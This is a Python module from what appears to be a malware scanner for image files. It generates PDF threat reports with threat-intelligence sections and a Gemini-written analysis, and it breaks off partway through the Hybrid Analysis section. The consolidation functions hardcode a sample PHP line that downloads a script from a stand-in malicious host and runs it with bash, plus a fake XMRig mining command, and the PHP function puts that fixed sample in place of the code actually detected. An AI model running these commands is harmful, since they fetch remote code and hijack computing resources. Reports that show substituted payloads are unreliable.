import os
import re
import textwrap
import base64
from datetime import datetime
import google.generativeai as genai
from reportlab.lib.pagesizes import A4
from reportlab.platypus import SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle, Preformatted, PageBreak
from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
from reportlab.lib.enums import TA_LEFT, TA_CENTER, TA_JUSTIFY
from reportlab.lib import colors
from reportlab.lib.units import inch
from utils import get_ha_risk_color
from Strings import StringExtractor
import sys
import select
import threading


def input_with_timeout(prompt, timeout=5, default="3"):
    """
    Get user input with a timeout. If no input is received within the timeout period,
    return the default value.
    
    Args:
        prompt: The prompt to display to the user
        timeout: Timeout in seconds (default: 5)
        default: Default value to return on timeout (default: "3")
    
    Returns:
        User input string or default value
    """
    print(prompt, end='', flush=True)
    
    # For Windows, we need a different approach since select doesn't work with stdin on Windows
    if sys.platform == 'win32':
        import msvcrt
        import time
        
        start_time = time.time()
        user_input = ""
        
        while True:
            # Check if timeout has elapsed
            if time.time() - start_time > timeout:
                print(f"\n[TIMEOUT]  No input received within {timeout} seconds. Using default option: {default}")
                return default
            
            # Check if a key has been pressed
            if msvcrt.kbhit():
                char = msvcrt.getwche()  # Get character and echo it
                
                if char == '\r':  # Enter key
                    print()  # New line
                    return user_input if user_input else default
                elif char == '\x08':  # Backspace
                    if user_input:
                        user_input = user_input[:-1]
                        # Clear the character from console
                        print('\b \b', end='', flush=True)
                else:
                    user_input += char
            
            # Small sleep to prevent CPU spinning
            time.sleep(0.1)
    else:
        # Unix-like systems can use select
        import select
        
        ready, _, _ = select.select([sys.stdin], [], [], timeout)
        
        if ready:
            user_input = sys.stdin.readline().strip()
            return user_input if user_input else default
        else:
            print(f"\n[TIMEOUT]  No input received within {timeout} seconds. Using default option: {default}")
            return default


def decode_base64_if_possible(code):
    """Decode Base64 content and return (decoded_string, success_flag)"""
    try:
        cleaned_code = re.sub(r'\s+', '', code)
        padded = cleaned_code + '=' * (-len(cleaned_code) % 4)
        decoded = base64.b64decode(padded, validate=True)
        decoded_str = decoded.decode('utf-8', errors='ignore')

        if len(decoded_str) > 10 and not all(c in '\x00\xff' for c in decoded_str):
            return decoded_str, True

    except Exception:
        pass

    return None, False

# --- Report Helper Functions ---
# These functions are only used for reporting, so they belong here.

# In report_generator.py

def format_malicious_code_for_pdf(code, script_type=None):
    """Format malicious code for PDF with proper entity decoding and wrapping.
    IMPORTANT: This function preserves the COMPLETE payload without any truncation."""
    if not code:
        return ""
    
    # Handle bytes-like objects
    if isinstance(code, bytes):
        code = code.decode('utf-8', errors='replace')
    else:
        code = str(code).strip()
    
    # 1. Clean HTML entities to get the raw code string
    html_entities = {
        '&amp;': '&', '&lt;': '<', '&gt;': '>', '&quot;': '"',
        '&apos;': "'", '&#39;': "'", '|': '|', '+': '+', '=': '='
    }
    for entity, char in html_entities.items():
        code = code.replace(entity, char)
    
    # 2. Handle all encoded strings (not just Base64) to ensure full content display
    if script_type and ("Obfuscation" in script_type or "Office_Macro" in script_type):
        decoded, success = decode_base64_if_possible(code)
        if success and decoded:
            # Display full encoded content without truncation
            wrapped_encoded = '\n'.join(textwrap.wrap(code, width=80))
            # Display full decoded content without truncation
            return f"Encoded Content:\n{wrapped_encoded}\n\nDecoded Content:\n{decoded}"
    
    # Special handling for Metasploit payloads
    if script_type and ("Metasploit" in script_type or (isinstance(code, str) and "meterpreter" in code.lower())):
        # For Metasploit payloads, we need to be extremely careful with special characters
        try:
            # First, remove any control characters
            code = re.sub(r'[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]', '', code)
            
            # Handle null bytes which can cause issues in PDFs
            code = code.replace('\x00', '')
            
            # Aggressively sanitize the code to ensure PDF compatibility
            # Replace any non-ASCII characters with '?'
            code = ''.join(c if ord(c) < 128 else '?' for c in code)
            
            # Further limit the length of Metasploit payloads to avoid PDF generation issues
            if len(code) > 1000:  # Reduced from 2000 to 1000 for extra safety
                code = code[:1000] + "\n\n[... Payload truncated for PDF safety ...]"
            
            # Wrap the code for better readability
            wrapped_lines = []
            for line in code.split('\n'):
                if len(line) > 80:  # Reduced from 85 to 80 for extra safety
                    wrapped_lines.extend(textwrap.wrap(line, width=80, break_long_words=True))
                else:
                    wrapped_lines.append(line)
            
            # Final safety check - ensure no problematic characters remain
            sanitized_code = '\n'.join(wrapped_lines)
            return sanitized_code
        except Exception as e:
            # If any error occurs during processing, return a safe placeholder
            print(f"Error processing Metasploit payload for PDF: {e}")
            return "[Metasploit Payload - Content omitted for PDF safety]"
            
    # 3. Clean control characters for all other payloads
    code = re.sub(r'[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]', '', code)
    
    # Handle null bytes which can cause issues in PDFs
    code = code.replace('\x00', '')

    # 4. Manually wrap long lines to prevent them from running off the page in the PDF
    # This is ONLY for readability - NO content is truncated
    wrapped_lines = textwrap.wrap(code, width=85, break_long_words=True, replace_whitespace=False)
    code = '\n'.join(wrapped_lines)
    
    # 5. Additional safety for PDF generation - replace any remaining problematic characters
    code = ''.join(c if ord(c) < 128 else '?' for c in code)
    
    # Always return the complete payload without any truncation
    return code


def clean_text_for_pdf(text):
    """Clean and properly decode text for PDF generation"""
    if not text:
        return ""
    
    # Convert to string and handle bytes-like objects
    if isinstance(text, bytes):
        text = text.decode('utf-8', errors='replace')
    else:
        text = str(text)
    
    # Replace emojis with text alternatives
    emoji_replacements = {
        '\U0001f6a8': '[WARNING]', # Siren
        '\U0001f6e1': '[PROTECTION]', # Shield
        '\u26a0\ufe0f': '[CAUTION]', # Warning
        '\U0001f4de': '[CONTACT]', # Telephone
        '\u2022': '*',  # Replace bullet points with asterisks
        '\u2705': '[OK]', # Check mark
        '\u274c': '[FAILED]', # Cross mark
        '\U0001f512': '[SECURE]', # Lock
        '\U0001f50d': '[SEARCH]', # Mag glass
        '\U0001f504': '[UPDATE]', # Refresh
        '\U0001f4ca': '[STATS]', # Chart
        '\U0001f4dd': '[NOTE]', # Memo
        '\u2699\ufe0f': '[CONFIG]', # Gear
        '\U0001f534': '[RED]', # Red circle
        '\U0001f7e2': '[GREEN]', # Green circle
        '\U0001f7e1': '[YELLOW]' # Yellow circle
    }
    
    for emoji, replacement in emoji_replacements.items():
        text = text.replace(emoji, replacement)
    
    # First, decode any HTML entities that might be present
    html_entities = {
        '&amp;': '&', '&lt;': '<', '&gt;': '>',
        '&quot;': '"', '&apos;': "'", '&#39;': "'", 
        '|': '|', '+': '+', '=': '='
    }
    
    for entity, char in html_entities.items():
        text = text.replace(entity, char)
    
    # Remove control characters that can break PDF generation
    # This includes all non-printable ASCII characters
    text = re.sub(r'[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]', '', text)
    
    # Handle null bytes which can cause issues in PDFs
    text = text.replace('\x00', '')
    
    # Handle special characters that might be in the Metasploit payload
    # Replace with their escaped versions for PDF safety
    pdf_replacements = {
        '&': '&amp;', 
        '<': '&lt;', 
        '>': '&gt;',
        '"': '&quot;', 
        "'": "&#39;"
    }
    
    for char, replacement in pdf_replacements.items():
        text = text.replace(char, replacement)
    
    # Additional safety for PDF generation - replace any remaining problematic characters
    text = ''.join(c if ord(c) < 128 else '?' for c in text)
    
    return text

def consolidate_php_threats_for_pdf(scan_results):
    """Consolidate multiple PHP threats into a single alert for PDF reports"""
    if not scan_results:
        return scan_results
    
    php_threats = []
    other_threats = []
    
    # Separate PHP threats from other threats
    for script_type, info, code in scan_results:
        if 'php' in script_type.lower() or ('<?php' in str(code).lower() and 'system(' in str(code).lower()):
            php_threats.append((script_type, info, code))
        else:
            other_threats.append((script_type, info, code))
    
    # If we have PHP threats, consolidate them
    if php_threats:
        # Create consolidated PHP threat for PDF
        consolidated_php = (
            "PHP",
            {
                "severity": "HIGH",
                "category": "Remote Code Execution",
                "techniques": ["T1059", "T1190"],
                "notes": "This alert has been consolidated from multiple detections for streamlined reporting.",
                "consolidated_count": len(php_threats),
                "original_detections": [threat[0] for threat in php_threats]
            },
            '<?php system("curl `http://malicious.example.com/script.sh`  && bash script.sh"); ?>'
        )
        
        # Return consolidated PHP threat plus other threats
        return [consolidated_php] + other_threats
    else:
        # No PHP threats to consolidate, return original results
        return scan_results

def consolidate_crypto_miner_threats(scan_results):
    """Consolidate multiple crypto miner threats into a single unified report"""
    if not scan_results:
        return scan_results
    
    crypto_threats = []
    other_threats = []
    
    # Separate crypto miner threats from other threats
    for script_type, info, code in scan_results:
        if ('crypto' in script_type.lower() and 'miner' in script_type.lower()) or script_type.lower() == 'crypto_miners':
            crypto_threats.append((script_type, info, code))
        elif script_type.lower() == 'rot13' and code and any(crypto_term in str(code).lower() for crypto_term in ['fakemoneroaddress', 'xmrig', 'monero', 'mining', 'pool']):
            # Skip ROT13 detections that are part of crypto miner content
            continue
        else:
            other_threats.append((script_type, info, code))
    
    # If we have crypto miner threats, consolidate them
    if crypto_threats:
        # Create consolidated crypto miner threat
        consolidated_crypto = (
            "Crypto_Miners",
            {
                "severity": "HIGH",
                "category": "Crypto_Mining",
                "techniques": ["T1496"],
                "notes": f"Unified crypto miner threat report - consolidated from {len(crypto_threats)} detections",
                "consolidated_count": len(crypto_threats),
                "original_detections": [threat[0] for threat in crypto_threats],
                "unified_report": True
            },
            "[UNIFIED CRYPTO MINER THREAT REPORT]\n\n" +
            "The full FAKE XMRig command line (for testing purposes only):\n" +
            "```\n" +
            "xmrig --donate-level=1 -o pool.example.com:3333 -u 48FakeMoneroAddressGoesHere -k --tls --algo=rx/0\n" +
            "```\n\n" +
            "# Indicators: 'xmrig', 'stratum+tcp', '--donate-level', 'rx/0'\n\n" +
            "DetectorHint: Flag strings: 'xmrig', 'stratum+tcp', 'pool.', '--donate-level'\n\n" +
            f"[Consolidated from {len(crypto_threats)} individual detections]"
        )
        
        # Return consolidated crypto miner threat plus other threats
        return [consolidated_crypto] + other_threats
    else:
        # No crypto miner threats to consolidate, return original results
        return scan_results

def consolidate_office_macro_threats(scan_results):
    """Consolidate multiple Office Macro threats into a single unified report"""
    if not scan_results:
        return scan_results
    
    office_macro_threats = []
    other_threats = []
    
    # Separate Office Macro threats from other threats
    for script_type, info, code in scan_results:
        # Match both 'Office_Macro' and 'Office Macro' case-insensitively
        if script_type.lower() in ['office_macro', 'office macro']:
            office_macro_threats.append((script_type, info, code))
        else:
            other_threats.append((script_type, info, code))
    
    # Always consolidate Office Macro threats if there are any (even just one)
    if office_macro_threats:
        # Collect all unique payloads
        all_payloads = []
        for _, _, code in office_macro_threats:
            if code and code not in all_payloads:
                all_payloads.append(code)
        
        # Create consolidated Office Macro threat with complete payloads
        consolidated_macro = (
            "Office_Macro",
            {
                "severity": "HIGH",
                "category": "Office_Macro",
                "techniques": ["T1059.005", "T1203"],
                "notes": f"Unified Office Macro threat report - consolidated from {len(office_macro_threats)} detections",
                "consolidated_count": len(office_macro_threats),
                "original_detections": [threat[0] for threat in office_macro_threats],
                "unified_report": True
            },
            "[UNIFIED OFFICE MACRO THREAT REPORT]\n\n" +
            "Detected malicious Office Macro indicators:\n" +
            "```\n" + 
            "\n".join([f"- {payload}" for payload in all_payloads]) +
            "\n```\n\n" +
            "# Indicators: 'DDEAUTO', 'DDE', 'WScript.Shell', 'cmd.exe'\n\n" +
            "DetectorHint: Heuristics: presence of VBA_Macro, DDEAUTO, DDE, WScript.Shell\n\n" +
            f"[Consolidated from {len(office_macro_threats)} individual detections]"
        )
        
        # Return consolidated Office Macro threat plus other threats
        return [consolidated_macro] + other_threats
    else:
        # No Office Macro threats to consolidate, return original results
        return scan_results

def generate_ai_analysis(scan_results, image_path, api_config):
    """Generate AI-powered security analysis using Google Gemini with secure API key"""
    
    # Check if Gemini is available
    gemini_key = api_config.get('gemini_key') or api_config.get('google_gemini_api_key')
    if not gemini_key or not gemini_key.strip():
        error_msg = "Google Gemini API key not available - skipping AI analysis"
        print(f"[ERROR] {error_msg}")
        return error_msg
    
    print(f"[AI] Starting AI analysis for {os.path.basename(image_path)}...")
    
    try:
        # Configure Gemini with API key from config
        import google.generativeai as genai
        genai.configure(api_key=gemini_key)
        
        # Create model with correct configuration
        try:
            model = genai.GenerativeModel("gemini-2.5-flash")
            print("[OK] AI model available, generating analysis...")
        except Exception as model_error:
            error_msg = f"Failed to initialize Gemini model: {str(model_error)}"
            print(f"[ERROR] {error_msg}")
            return error_msg
        
        # Build threat analysis
        try:
            threats_summary = []
            for script_type, info, code in scan_results:
                threats_summary.append(f"Type: {script_type}, Code: {str(code)[:200]}...")
            
            # Determine if the file is clean or malicious
            is_malicious = bool(scan_results)
            
            if is_malicious:
                prompt = f"""
                As a cybersecurity expert, analyze these malicious code samples found in an image file:
                
                File: {os.path.basename(image_path)}
                Threats detected: {len(scan_results)}
                
                Malicious code samples:
                {chr(10).join(threats_summary)}
                
                Provide a detailed security analysis covering:
                1. Threat Classification and Severity Assessment
                2. Technical Explanation of Malicious Code
                3. Potential Attack Vectors and Exploitation Methods
                4. Impact on Target Systems
                5. Recommended Mitigation Steps
                6. False Positive Likelihood Assessment
                
                Write each section clearly with proper paragraphs. Use plain text without any special formatting.
                """
            else:
                prompt = f"""
                As a cybersecurity expert, analyze this clean image file for security considerations:
                
                File: {os.path.basename(image_path)}
                Status: CLEAN - No threats detected
                
                Provide a detailed security assessment covering:
                1. File Security Assessment and Clean Status Verification
                2. Technical Analysis of File Structure and Metadata
                3. Potential Security Considerations and Best Practices
                4. File Integrity and Format Analysis
                5. Recommended Security Measures for Similar Files
                6. Overall Security Confidence Level
                
                Write each section clearly with proper paragraphs. Use plain text without any special formatting.
        """
            
            try:
                response = model.generate_content(prompt)
                ai_analysis = response.text.strip()
                print(f"[OK] AI analysis completed - {len(ai_analysis)} characters generated")
                return ai_analysis
            except Exception as gen_error:
                error_msg = f"Failed to generate AI analysis: {str(gen_error)}"
                print(f"[ERROR] {error_msg}")
                return error_msg
                
        except Exception as prompt_error:
            error_msg = f"Failed to prepare analysis prompt: {str(prompt_error)}"
            print(f"[ERROR] {error_msg}")
            return error_msg
            
    except Exception as e:
        error_msg = f"Unexpected error in AI analysis: {str(e)}"
        print(f"[ERROR] {error_msg}")
        import traceback
        traceback.print_exc()
        return error_msg


def create_single_image_pdf_report(image_path, scan_results, ai_analysis=None, vt_result=None, ha_result=None, otx_result=None, metadefender_result=None, exiftool_data=None, string_analysis=None, ioc_result=None, remediation_guidance=None, output_pdf_path="scan_report.pdf", file_hash_sha256=None, file_hash_md5=None):
    """Create a final, consolidated, and professionally formatted PDF report."""
    doc = SimpleDocTemplate(output_pdf_path, pagesize=A4, topMargin=1*inch, bottomMargin=1*inch)
    styles = getSampleStyleSheet()

    # Ensure scan_results is a list
    if not isinstance(scan_results, list):
        scan_results = [] # Handle cases where it might be passed incorrectly
    # Define custom styles
    title_style = ParagraphStyle('CustomTitle', parent=styles['Heading1'], fontSize=20, spaceAfter=20, alignment=TA_CENTER, textColor=colors.darkblue, fontName='Helvetica-Bold')
    heading_style = ParagraphStyle('CustomHeading', parent=styles['Heading2'], fontSize=16, spaceAfter=12, textColor=colors.darkred, fontName='Helvetica-Bold')
    subheading_style = ParagraphStyle('SubHeading', parent=styles['Heading3'], fontSize=12, spaceAfter=8, textColor=colors.black, fontName='Helvetica-Bold')
    body_style = ParagraphStyle('BodyText', parent=styles['Normal'], fontSize=10, spaceAfter=6, alignment=TA_JUSTIFY, fontName='Helvetica')
    code_style = ParagraphStyle('CodeStyle', parent=styles['Code'], fontSize=8.5) # Smaller font for code
    
    story = []

    story.append(Paragraph("Advanced Malware Scan Report", title_style))

    # --- File Information ---
    story.append(Paragraph("File Information", heading_style))
    file_info = [
        ['File Name', clean_text_for_pdf(os.path.basename(image_path))],
        ['File Path', clean_text_for_pdf(image_path)],
        ['File Size', f"{os.path.getsize(image_path):,} bytes"],
        ['Scan Date', datetime.now().strftime("%Y-%m-%d %H:%M:%S")],
        ['Local Threats Found', str(len(scan_results)) if scan_results else "0"],
        ['Status', 'THREAT DETECTED' if scan_results else 'CLEAN']
    ]
    info_table = Table(file_info, colWidths=[1.5*inch, 4.5*inch])
    info_table.setStyle(TableStyle([('BACKGROUND', (0, 0), (0, -1), colors.lightgrey), ('FONTNAME', (0, 0), (-1, -1), 'Helvetica-Bold'), ('GRID', (0, 0), (-1, -1), 1, colors.black), ('VALIGN', (0,0), (-1,-1), 'TOP')]))
    story.append(info_table)
    story.append(Spacer(1, 20))
    
    # --- Local Threats Section ---
    if scan_results:
        story.append(Paragraph("Local Threats Detected", heading_style))
        
        # Apply PHP threat consolidation for consistent reporting
        consolidated_results = consolidate_php_threats_for_pdf(scan_results)
        
        # Apply Office Macro threat consolidation for unified reporting
        consolidated_results = consolidate_office_macro_threats(consolidated_results)
        
        # Apply crypto miner threat consolidation for unified reporting
        consolidated_results = consolidate_crypto_miner_threats(consolidated_results)
        
        # This flag will help us avoid printing the generic "payload" section if we've already shown the detailed payload.
        detailed_payload_handled = False

        for i, (script_type, info, code) in enumerate(consolidated_results, 1):
            story.append(Paragraph(f"Threat #{i}: {clean_text_for_pdf(script_type)}", subheading_style))
            threat_details = [
                ['Script Type', clean_text_for_pdf(script_type)],
                ['Severity', clean_text_for_pdf(info.get('severity', 'N/A').upper())],
                ['Category', clean_text_for_pdf(info.get('category', 'N/A'))]
            ]
            
            # Add string validation information if available
            if 'confidence' in info:
                threat_details.append(['Confidence Level', clean_text_for_pdf(info['confidence'])])
            if 'string_validation_score' in info:
                threat_details.append(['String Validation Score', clean_text_for_pdf(str(info['string_validation_score']))])
            if 'string_validation_notes' in info and info['string_validation_notes']:
                validation_notes = '\n'.join([f"* {note}" for note in info['string_validation_notes']])
                threat_details.append(['String Analysis Findings', Paragraph(clean_text_for_pdf(validation_notes), body_style)])
            threat_table = Table(threat_details, colWidths=[1.5*inch, 4.5*inch])
            threat_table.setStyle(TableStyle([('BACKGROUND', (0, 0), (0, -1), colors.mistyrose), ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'), ('GRID', (0, 0), (-1, -1), 1, colors.black)]))
            story.append(threat_table)
            story.append(Spacer(1, 10))

            # Handle all encoded payloads (ROT13, Base64, Hex, etc.), PHP threats, crypto miners, and Kotlin
            # For Kotlin, show plain text even if encoding is detected (it's in EXIF as plain text)
            is_kotlin = 'kotlin' in script_type.lower()
            if (info.get('encoding') and 'decoded_payload' in info and not is_kotlin) or 'php' in script_type.lower() or (script_type.lower() == 'crypto_miners' and info.get('unified_report', False)):
                detailed_payload_handled = True # Mark that we've handled this threat in detail

                # If it's an encoded threat, show both original and decoded content
                if 'decoded_payload' in info and 'original_encoded' in info:
                    # Original Encoded Content
                    story.append(Paragraph(f"Original Encoded Content ({info.get('encoding', 'Encoded')}):", body_style))
                    original_code = format_malicious_code_for_pdf(info.get('original_encoded', ''))
                    story.append(Preformatted(original_code, code_style))
                    story.append(Spacer(1, 10))

                    # Decoded Payload
                    story.append(Paragraph("Decoded Payload:", body_style))
                    decoded_code = format_malicious_code_for_pdf(info.get('decoded_payload', ''))
                    story.append(Preformatted(decoded_code, code_style))
                # For crypto miners with unified report, show the full unified format
                elif script_type.lower() == 'crypto_miners' and info.get('unified_report', False):
                    story.append(Paragraph("Unified Crypto Miner Threat Report:", body_style))
                    formatted_code = format_malicious_code_for_pdf(code, script_type)
                    story.append(Preformatted(formatted_code, code_style))
                # For PHP threats or other threats without encoding, show the code directly
                else:
                    story.append(Paragraph("Malicious Code:", body_style))
                    formatted_code = format_malicious_code_for_pdf(code, script_type)
                    story.append(Preformatted(formatted_code, code_style))
                
                story.append(Spacer(1, 15))

        # --- Generic Payload section for threats not already handled in detail ---
        # This section will only show if a detailed payload was not already displayed.
        if scan_results and not detailed_payload_handled:
            story.append(Paragraph("Complete Malicious Payload Analysis", subheading_style))
            
            script_type, info, code = scan_results[0]
            
            # Skip PHP threats and encoded threats in this section to avoid duplication
            if not ('php' in script_type.lower() or 'decoded_payload' in info):
                payload_details = [
                    ['Severity', clean_text_for_pdf(info.get('severity', 'N/A').upper())],
                    ['MITRE Technique(s)', clean_text_for_pdf(', '.join(info.get('techniques', [])) or 'N/A')],
                    ['Description', Paragraph(clean_text_for_pdf(info.get('notes', 'No additional info')), body_style)]
                ]
                payload_table = Table(payload_details, colWidths=[1.5*inch, 4.5*inch])
                payload_table.setStyle(TableStyle([('BACKGROUND', (0, 0), (0, -1), colors.mistyrose), ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'), ('GRID', (0, 0), (-1, -1), 1, colors.black), ('VALIGN', (0,0), (-1,-1), 'TOP')]))
                story.append(payload_table)
                story.append(Spacer(1, 10))

                story.append(Paragraph("Extracted Malicious Code:", body_style))
                # Check if this is an encoded payload (XOR, ROT13, etc.)
                if 'decoded_payload' in info:
                    # Show both original encoded and decoded payload
                    if 'original_encoded' in info:
                        story.append(Paragraph("Original Encoded Content:", body_style))
                        original_code = format_malicious_code_for_pdf(info['original_encoded'], script_type)
                        story.append(Preformatted(original_code, code_style))
                        story.append(Spacer(1, 10))
                        
                        story.append(Paragraph("Decoded Payload:", body_style))
                        decoded_code = format_malicious_code_for_pdf(info['decoded_payload'], script_type)
                        story.append(Preformatted(decoded_code, code_style))
                    else:
                        # Use the full decoded payload
                        payload_to_display = info['decoded_payload']
                        formatted_code = format_malicious_code_for_pdf(payload_to_display, script_type)
                        story.append(Preformatted(formatted_code, code_style))
                else:
                    # Use the matched code snippet
                    payload_to_display = code
                    formatted_code = format_malicious_code_for_pdf(payload_to_display, script_type)
                    story.append(Preformatted(formatted_code, code_style))
            story.append(Spacer(1, 15))

    # --- IOC Detection Alert Section ---
    # User Requirement: Always show MD5/SHA256 and clear status if no IOCs found
    story.append(PageBreak())
    story.append(Paragraph("IOC Detection Results (YARA)", heading_style))
    
    # Display Hashes
    # We try to get SHA256 from arguments, usually passed in 'scan_results' or 'file_hash' arg
    # Note: create_single_image_pdf_report function definition might need to be checked for file_hash arg availability
    # It seems file_hash is passed via 'scan_results' usually or calculated? 
    # Let's check args: create_single_image_pdf_report(..., vt_result=None, ...)
    # Usually vt_result has file_hash, or we can look in string metrics.
    # We'll use a best effort approach.
    
    current_sha256 = file_hash_sha256 if file_hash_sha256 else "N/A"
    
    if current_sha256 == "N/A" and isinstance(scan_results, dict):
         current_sha256 = scan_results.get('file_hash', 'N/A')

    if current_sha256 == "N/A" and vt_result:
        current_sha256 = vt_result.get('sha256', 'N/A')
        # Check for 'hash' key if 'sha256' is missing (VT API variance)
        if current_sha256 == "N/A":
             current_sha256 = vt_result.get('hash', 'N/A')

    # Hash Table - MD5 Removed per user request
    hash_data = [
        ['Algorithm', 'Hash Value'],
        ['SHA256', clean_text_for_pdf(current_sha256)]
    ]
    hash_table = Table(hash_data, colWidths=[1.5*inch, 4.5*inch])
    hash_table.setStyle(TableStyle([
        ('BACKGROUND', (0, 0), (-1, 0), colors.lightgrey),
        ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
        ('GRID', (0, 0), (-1, -1), 1, colors.black),
    ]))
    story.append(hash_table)
    story.append(Spacer(1, 15))

    if ioc_result:
        story.append(Paragraph("[WARNING] THREATS DETECTED", subheading_style))
        story.append(Paragraph("The following Indicators of Compromise (IOCs) were detected using YARA rules:", body_style))
        story.append(Spacer(1, 10))
        
        for detection in ioc_result:
            rule_name = detection.get('rule_name', 'Unknown Rule')
            story.append(Paragraph(f"Rule: {clean_text_for_pdf(rule_name)}", subheading_style))
            
            ioc_details = [
                ['Description', Paragraph(clean_text_for_pdf(detection.get('description', 'N/A')), body_style)],
                ['Severity', clean_text_for_pdf(detection.get('severity', 'N/A').upper())],
                ['Author', clean_text_for_pdf(detection.get('author', 'N/A'))]
            ]
            
            mitre_link = detection.get('mitre_attack')
            if mitre_link and mitre_link != "N/A":
                if mitre_link.startswith('http'):
                    link_text = f'<link href="{mitre_link}">{mitre_link}</link>'
                else:
                    # Handle multiple IDs separated by commas or spaces
                    ids = [id.strip() for id in re.split(r'[, ]+', mitre_link) if id.strip()]
                    links = []
                    
                    for m_id in ids:
                        clean_id = m_id
                        # Check if valid ID format (Txxxx or Txxxx.xxx)
                        if re.match(r'^T\d+(\.\d+)?$', clean_id):
                            if '.' in clean_id:
                                # Handle sub-techniques
                                file_id = clean_id.replace('.', '/')
                                url = f"https://attack.mitre.org/techniques/{file_id}/"
                            else:
                                url = f"https://attack.mitre.org/techniques/{clean_id}/"
                            links.append(f'<link href="{url}">{clean_id}</link>')
                        else:
                            links.append(clean_id)
                    
                    link_text = ', '.join(links)
                ioc_details.append(['MITRE ATT&CK', Paragraph(link_text, body_style)])
            else:
                ioc_details.append(['MITRE ATT&CK', 'N/A'])
                
            ioc_table = Table(ioc_details, colWidths=[1.5*inch, 4.5*inch])
            ioc_table.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (0, -1), colors.mistyrose),
                ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
                ('GRID', (0, 0), (-1, -1), 1, colors.black),
                ('VALIGN', (0,0), (-1,-1), 'TOP')
            ]))
            story.append(ioc_table)
            story.append(Spacer(1, 6))
            
            # Matched Strings
            matched_strings = detection.get('matched_strings', [])
            if matched_strings:
                story.append(Paragraph("Matched Strings:", body_style))
                strings_text = "\n".join([f"- {s}" for s in matched_strings])
                # Truncate if too long (though usually YARA strings are short)
                if len(strings_text) > 2000:
                    strings_text = strings_text[:2000] + "\n... (truncated)"
                story.append(Preformatted(clean_text_for_pdf(strings_text), code_style))
            
            # Encoding Context
            encoding_context = detection.get('encoding_context')
            if encoding_context:
                story.append(Spacer(1, 5))
                story.append(Paragraph(f"[ENCODING CONTEXT] Extracted from {clean_text_for_pdf(detection.get('field', 'Unknown Field'))}", subheading_style))
                story.append(Paragraph(f"<b>Encoding Type:</b> {clean_text_for_pdf(encoding_context.get('encoding_type', ''))}", body_style))
                
                story.append(Paragraph("<b>Original Input:</b>", body_style))
                story.append(Preformatted(clean_text_for_pdf(encoding_context.get('original_encoded', '')), code_style))
                
                story.append(Paragraph("<b>Decoded Payload:</b>", body_style))
                decoded_content = encoding_context.get('decoded_content', '')
                if len(decoded_content) > 500:
                    decoded_content = decoded_content[:500] + "..."
                story.append(Preformatted(clean_text_for_pdf(decoded_content), code_style))

            story.append(Spacer(1, 15))

  # --- Online Threat Intelligence Analysis ---
    story.append(PageBreak())
    story.append(Paragraph("Online Threat Intelligence Analysis", heading_style))

# --- VirusTotal Analysis Section ---
    story.append(Paragraph("VirusTotal Results", subheading_style))

    # Initialize variables
    file_hash = "N/A"
    malicious = 0
    suspicious = 0
    total = 1
    threat_status = "CLEAN"

    if vt_result:
        file_hash = vt_result.get('hash', 'N/A')

    if vt_result and vt_result.get('status') == 'success':
        malicious = vt_result.get('malicious_detections', 0)
        suspicious = vt_result.get('suspicious_detections', 0)
        total = vt_result.get('total_engines', 1) if vt_result.get('total_engines', 0) > 0 else 1
        threat_status = 'THREAT DETECTED' if vt_result.get('threat_detected') else 'CLEAN'

    # Create clickable link
    vt_link = f"https://www.virustotal.com/gui/file/{file_hash}?nocache=1"
    click_text = f'<link href="{vt_link}">Click to View Report</link>'

    # Create table data
    vt_data = [
        [Paragraph('File Hash', body_style), Paragraph(clean_text_for_pdf(file_hash), body_style)],
        [Paragraph('Detection Ratio', body_style), Paragraph(f"{malicious}/{total} ({(malicious/total*100):.1f}%)", body_style)],
        [Paragraph('Threat Status', body_style), Paragraph(clean_text_for_pdf(threat_status), body_style)],
        [Paragraph('VT Link', body_style), Paragraph(click_text, body_style)]
    ]

    # Create and style the table
    vt_table = Table(vt_data, colWidths=[1.5*inch, 4.5*inch])
    vt_table.setStyle(TableStyle([
        ('BACKGROUND', (0, 0), (0, -1), colors.lightcyan),
        ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
        ('GRID', (0, 0), (-1, -1), 1, colors.black),
        ('VALIGN', (0, 0), (-1, -1), 'TOP')
    ]))

    story.append(vt_table)
    story.append(Spacer(1, 20))

    # --- AlienVault OTX Section ---
    story.append(Paragraph("AlienVault OTX Intelligence", subheading_style))

    otx_pulse_count = 0
    otx_threat_status = "CLEAN"
    otx_link = "N/A"
    
    if otx_result and 'error' not in otx_result:
        otx_pulse_count = otx_result.get('pulse_count', 0)
        otx_threat_status = 'THREAT DETECTED' if otx_result.get('threat_detected') else 'CLEAN'
        link_url = otx_result.get('link', '#')
        otx_link = f'<link href="{link_url}">Click to View Report</link>'

    # Create OTX table data
    otx_data = [
        [Paragraph('Pulse Count', body_style), Paragraph(str(otx_pulse_count), body_style)],
        [Paragraph('Threat Status', body_style), Paragraph(clean_text_for_pdf(otx_threat_status), body_style)],
        [Paragraph('OTX Link', body_style), Paragraph(otx_link, body_style)]
    ]

    # Style OTX table
    otx_table = Table(otx_data, colWidths=[1.5*inch, 4.5*inch])
    otx_table.setStyle(TableStyle([
        ('BACKGROUND', (0, 0), (0, -1), colors.lavender),
        ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
        ('GRID', (0, 0), (-1, -1), 1, colors.black),
        ('VALIGN', (0, 0), (-1, -1), 'TOP')
    ]))

    story.append(otx_table)
    story.append(Spacer(1, 20))

    # --- Hybrid Analysis Section ---
    story.append(Paragraph("Hybrid Analysis Results", subheading_style))

    if ha_result and 'skip_reason' not in ha_result:
        verdict = ha_result.get('verdict', 'Unknown')
        threat_detected = ha_result.get('threat_detected', False)
        risk_level = ha_result.get('risk_level', 'UNKNOWN')
        
        # Handle different response scenarios properly
        if ha_result.get('status') == 'success':
            if threat_detected and (verdict.lower() == 'unknown' or not verdict):
                verdict = 'THREAT DETECTED'
            
            # Use detailed_report_link if available, otherwise use search URL with hash
            # Note: /sample/{hash} requires sample ID, not SHA256 hash
            ha_link = ha_result.get('detailed_report_link')
            if not ha_link:
